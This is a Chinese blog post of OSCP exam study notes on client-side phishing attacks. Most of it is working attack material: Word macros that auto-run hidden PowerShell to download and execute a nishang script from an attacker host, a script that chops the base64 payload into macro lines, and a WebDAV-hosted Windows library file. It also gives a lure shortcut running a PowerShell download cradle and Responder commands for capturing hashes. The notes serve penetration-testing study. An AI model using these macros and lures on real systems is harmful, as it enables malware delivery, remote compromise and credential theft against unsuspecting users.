---
title: "客户端攻击"
published: 2024-10-11T14:54:00.000+00:00
description: "后缀建议为doc或者docm 宏攻击代码： 字符串base64编码内容： 配合nishang: py脚本分割： 如果base64不行，不如直接明文： powershell.exe -nop -noni -w hidden -exec byp"
category: "OSCP笔记"
tags: ["钓鱼", "客户端攻击"]
draft: false
lang: zh_CN
---
## 宏

后缀建议为doc或者docm

宏攻击代码：

```
Sub AutoOpen()
    MyMacro
End Sub

Sub Document_Open()
    MyMacro
End Sub

Sub MyMacro()
    Dim Str As String
    
     Str = Str + "powershell.exe -nop -w hidden -e SUVYKE5ldy1PYmplY"
     Str = Str + "3QgU3lzdGVtLk5ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5"
     Str = Str + "nKGh0dHA6Ly8xOTIuMTY4LjQ1LjI0MC9uaXNoYW5nLnBzMSkKC"
     Str = Str + "g=="

    CreateObject("Wscript.Shell").Run Str
End Sub
```

字符串base64编码内容：
配合nishang:

```
iex(new-object net.webclient).downloadstring("http://192.168.45.240/nishang.ps1")

IEX(New-Object System.Net.WebClient).DownloadString('http://192.168.45.240/nishang.ps1')

echo 'IEX(New-Object System.Net.WebClient).DownloadString('http://192.168.45.240/nishang.ps1')
'|base64

```
py脚本分割：
```
str = "powershell.exe -nop -w hidden -e SUVYKE5ldy1PYmplY3QgU3lzdGVtLk5ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5nKGh0dHA6
Ly8xOTIuMTY4LjQ1LjI0MC9uaXNoYW5nLnBzMSkKCg=="

n = 50

for i in range(0, len(str), n):
	print("Str = Str + " + '"' + str[i:i+n] + '"')
```

如果base64不行，不如直接明文：

```
Sub AutoOpen()
    MyMacro
End Sub

Sub Document_Open()
    MyMacro
End Sub

Sub MyMacro()
    Dim Str As String
    
     Str = "powershell.exe -nop -w hidden -c IEX(New-Object System.Net.WebClient).DownloadString('http://192.168.45.240/nishang.ps1')"

    CreateObject("Wscript.Shell").Run Str
End Sub

```

powershell.exe -nop -noni -w hidden -exec bypass -enc

## 库文件

1、开启webdav服务：

```
安装
pip3 install wsgidav

创建一个文件夹，然后运行：
/home/kali/.local/bin/wsgidav --host=0.0.0.0 --port=80 --auth=anonymous --root /home/kali/webdav/
```

2、创建库文件

文件名：config.Library-ms

修改URL就好：

```
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
<name>@windows.storage.dll,-34582</name>
<version>6</version>
<isLibraryPinned>true</isLibraryPinned>
<iconReference>imageres.dll,-1003</iconReference>
<templateInfo>
<folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType>
</templateInfo>
<searchConnectorDescriptionList>
<searchConnectorDescription>
<isDefaultSaveLocation>true</isDefaultSaveLocation>
<isSupported>false</isSupported>
<simpleLocation>
<url>http://192.168.45.227</url>
</simpleLocation>
</searchConnectorDescription>
</searchConnectorDescriptionList>
</libraryDescription>
```

```
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
<name>@windows.storage.dll,-34582</name>
<version>6</version>
<isLibraryPinned>true</isLibraryPinned>
<iconReference>imageres.dll,-1003</iconReference>
<templateInfo>
<folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType>
</templateInfo>
<searchConnectorDescriptionList>
<searchConnectorDescription>
<isDefaultSaveLocation>true</isDefaultSaveLocation>
<isSupported>false</isSupported>
<simpleLocation>
<cr><url>http://192.168.45.227</url></cr>
</simpleLocation>
</searchConnectorDescription>
</searchConnectorDescriptionList>
</libraryDescription>
```


3、在wevdav下面放一个快捷方式

名字随便就好，这里是automatic_configuration，引诱点击即可：

内容为powershell一句话上线：

```
powershell.exe -c "IEX(New-Object System.Net.WebClient).DownloadString('http://192.168.45.197:81/nishang.ps1')
```


## 第二种方式

https://github.com/xct/hashgrab

```
python3 hashgrab.py <ip> <output>

sudo responder -i 192.168.45.197 -I tun0

.lnk文件
```